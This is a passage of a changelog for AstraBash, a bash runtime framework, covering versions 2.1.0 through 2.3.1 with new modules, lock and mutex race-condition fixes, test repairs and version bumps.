  - `ab::resolver::print_tree MODULE_ID` — indented dependency tree (cycle-proof depth guard)
  - `ab::resolver::invalidate_cache` — memo reset
  - Optional dependencies (registry meta `optional_deps`) resolve only when registered; unregistered required deps surface the proper `MODULE_NOT_FOUND` error at load time
- **`bin/ab` lost its executable bit in git** — `git update-index --chmod=+x` applied; `ab …` now runs directly from a fresh clone
- **`tests/modules/test_docker.sh` aborted under `set -e`** — the graceful-degradation checks called `ab::docker::ps` etc. without guarding the non-zero exit, killing the whole script before the Results section; now captured with `RC=0; cmd || RC=$?`
- **`tests/modules/test_http.sh` died with SIGPIPE (exit 141)** — `printf '%s' "$RESPONSE" | grep -q '"url"'` raced grep's early exit on large responses; replaced with a pure-bash `[[ … == *…* ]]` pattern match
- **`generated/` assets were never committed** — fresh clones failed `tests/integration/test_health_check.sh` (`index.sh` missing). `ab build` output (`autoload.map`, `manifests.cache`, `index.sh`) is now tracked in git
- **`runtime/lock.sh` — race condition in the file-lock subsystem** (flaky `tests/runtime/test_lock.sh`: `expected=5 got=4`). Two root causes:
  1. `owner_pid="$(cat lock_dir/pid)"` aborted callers running under `set -e` whenever the pid file was missing (the transient window between a process's atomic `mkdir` and its pid write) — the victim subshell died inside `ab::lock::acquire` and its critical-section update was lost. Reads are now failure-proof (`cat … || printf ''`)
  2. Lock ownership used `$$`, which in bash subshells is the *parent* shell's pid — every sibling subshell therefore "owned" every sibling's lock. Ownership now uses the real process id (`${BASHPID:-${$}}`, read as a direct expansion, never via command substitution)
  - Additionally `release` refuses to remove a lock whose pid file is empty or doesn't match the caller (previously an empty pid file let any process delete a live lock), and stale-lock detection validates the pid is numeric before `kill -0`
- **`modules/mutex` — same pid-identity defect** (`$$` → `${BASHPID:-${$}}` in acquire/try_acquire/release ownership checks) plus two broken stderr prefixes (`utex]` → `[mutex]`)

### Changed
- **Version**: 2.3.0 → 2.3.1 (`runtime/kernel.sh`, `bin/ab`, `astrabash.sh`, README badges, `docs/index.md`)
- **`.gitignore`**: runtime `cache/*` contents ignored (`.gitkeep` preserved); stray test artifacts `cache/memo_test*` removed from tracking

### Verified
- Full test suite: **65/65 test files green** (runtime, integration, modules — thousands of assertions) across repeated runs
- Smoke checks: `ab::import str/math/log`, `ab doctor`, `ab health`, `ab build`, `ab version` all pass

---

## [2.3.0] — 2026-05-28

### Added
- **`ab::profiler::checkpoint NAME`** — record a named milestone with elapsed-since-boot time
- **`ab::profiler::top_n [N]`** — report the N slowest tracked functions (pure-shell sort)
- **`ab::profiler::summary`** — always-available one-liner boot summary
- **`ab::compat::assoc_count ARRAY [VAR]`** — fork-free associative array element count; variable-output form avoids any subshell
- **`_AB_REG_LOADED_COUNT`** integer counter in `registry.sh` — `mark_loaded` increments it (idempotent, no double-count); `stats()` reads it directly with zero forks
- **`modules/clipboard`** — cross-platform clipboard: `copy`, `paste`, `clear`, `copy_file`, `available`, `backend`; backends: pbcopy, wl-copy, xclip, xsel, clip.exe
- **`modules/notify`** — desktop notifications: `send`, `info`, `warn`, `error`, `success`, `available`, `backend`; backends: notify-send, osascript, terminal-notifier, kdialog
- **`modules/mutex`** — named mutexes with atomic `mkdir(2)`: `acquire`, `release`, `with`, `try_acquire`, `is_held`, `owner`, `list`, `release_all`, `wait`; stale-lock recovery via `kill -0`; configurable `AB_MUTEX_DIR`
- **`modules/format`** — pure-shell formatting: `bytes`, `duration_s/ms`, `number` (thousands separators), `percent`, `truncate`, `pad_right/left/center`, `csv_row`, `tsv_row`, `json_str`, `table` (ASCII box), `banner`, `hr`
- **`bin/ab health [--verbose]`** — quick runtime health check command
- **`bin/ab changelog [N]`** — show recent git history or CHANGELOG.md
- **`manifests.cache` format v2** — 8-field format adds `EXPORTS` between `TAGS` and `DIR`; kernel parser supports both v1 (legacy) and v2 (backward-compatible)
- **`tests/modules/test_format.sh`** — comprehensive format module test suite
- **`tests/modules/test_mutex.sh`** — comprehensive mutex module test suite
- **`tests/modules/test_clipboard.sh`** — clipboard module tests (backend-aware, gracefully skips when unavailable)
- **`tests/modules/test_notify.sh`** — notify module tests (backend-aware, gracefully skips when unavailable)
- **`tests/bench_core.sh`** — core benchmark suite: boot time, string ops, array ops, cache ops
- **`tests/runtime/test_runtime_perf.sh`** — runtime performance regression tests
- **Makefile**: `test-parallel` target (parallel test execution), `test-format`, `test-mutex`, `test-clipboard`, `test-notify` individual targets, `clean-cache` target

### Fixed
- **`runtime/events.sh::ab::events::on`** — replaced `printf | grep -qxF` subshell in duplicate-handler detection with pure-shell `case` pattern match (eliminates fork per registration)
- **`runtime/registry.sh::stats()`** — replaced all `wc -w` subshell pipelines with fork-free `ab::compat::assoc_count` calls
- **`runtime/cache.sh::l1::count()`** — replaced `wc -w` subshell with `ab::compat::assoc_count _AB_CACHE_L1_DATA`
- **`runtime/manifest.sh::register_from_cache()`** — fixed useless `for d in ${deps}; do break; done` loop (replaced with `[[ -n "${deps}" ]] && ab::registry::set_deps`); now properly handles `EXPORTS` parameter
- **`bin/ab::_ab_hrtime_ms()`** — fixed fragile `printf | head -c 13` approach; now uses `$(( ${EPOCHREALTIME/./} / 1000 ))` (arithmetic-only, no subshell)
- **`runtime/compat.sh::assoc_count()`** — made nounset-safe: bash 4.x raises "unbound variable" on `${#assoc[@]}` for empty declared arrays with `set -u`; now uses `set +u` guard

### Changed
- **Version**: 2.2.0 → 2.3.0 (`runtime/kernel.sh`, `bin/ab`)
- **`manifests.cache` header**: updated to document 8-field format
- **`astrabash.sh`**: version comment updated to 2.3.0, ultra boot mode documented

---

## [2.2.0] — 2026-05-27

### Added
- `ab::registry::set_exports` — track exported functions per module in the registry
- `_AB_REG_EXPORTS` associative array in registry
- `ab::compat::assoc_has`, `ab::compat::assoc_unset` — extended compat layer API
- `AB_BOOT_MODE=ultra` — zero-subshell, zero-find boot via `manifests.cache` + `autoload.map`
- `ab::events::emit_async`, `ab::events::wait_for`, `ab::events::use_middleware` — extended event bus
- `ab::capability::require`, `ab::capability::detect_all` — enhanced capability system
- Parallel execution support in `tests/runner.sh` (`--parallel`, `--jobs N`)
- TAP output format in `tests/runner.sh` (`--tap`)
- `tests/runner.sh --fail-fast` mode
- `ab::resolver::resolve_dep_order` — topological dependency sort
- `ab::context::push`, `ab::context::pop` — call-stack context management

### Fixed
- `ab::autoload::_create_stub` — stub generation now handles namespaced functions correctly
- `ab::lock::acquire` — stale lock detection improved with owner-alive check
- `ab::signal::trap_all` — now properly restores traps on cleanup

### Changed
- `AB_BOOT_MODE=fast` now uses `autoload.map` for O(1) module lookup
- Dependency resolver upgraded to full topological sort (Kahn's algorithm)
- Plugin lifecycle hooks now support `on_activate`, `on_deactivate`, `on_error`

---

## [2.1.0] — 2026-05-26

### Added
- Initial public release of AstraBash runtime framework
- 42 production-ready modules: str, arr, math, json, http, file, log, config, env, cli, and more
- Runtime subsystems: kernel, compat, registry, cache, events, capability, manifest, resolver, autoload, plugin, profiler, signal, lock, error, context
- `bin/ab` CLI: build, generate, bundle, doctor, validate, optimize, list, inspect, profile, bench, test, search, run, init, lint, graph, new module/plugin
- Boot modes: fast, scan, minimal, preload
- Module manifest system with dependency resolution
- Plugin architecture with lifecycle hooks and event subscriptions
- L1 (in-memory) + L2 (filesystem) cache system
- Structured error handling with stack traces
- Signal management with cleanup hooks
- Profiling and benchmarking tools
- Comprehensive test suite (50+ test files)

---
